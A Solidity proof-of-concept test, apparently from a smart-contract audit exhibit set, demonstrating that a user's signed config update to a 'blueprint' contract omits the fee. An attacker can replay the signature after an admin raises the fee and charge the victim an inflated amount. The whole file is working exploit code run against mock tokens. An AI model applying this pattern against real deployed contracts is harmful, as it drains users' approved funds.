// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_456_L06_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private attacker = address(0xB0B);
    address private victim;
    bytes32 private reqID;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupPayment();
        _setupVictimDeployment();

        string memory updated = "updatedConfig";
        bytes memory sig = _signUpdate(updated);

        // Admin raises the fee after the victim signed for the old fee.
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1000e18);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, updated, sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim was not charged the inflated fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictimDeployment() private {
        mockToken.mint(victim, 2000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        reqID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
    }

    function _signUpdate(string memory updated) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updated, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
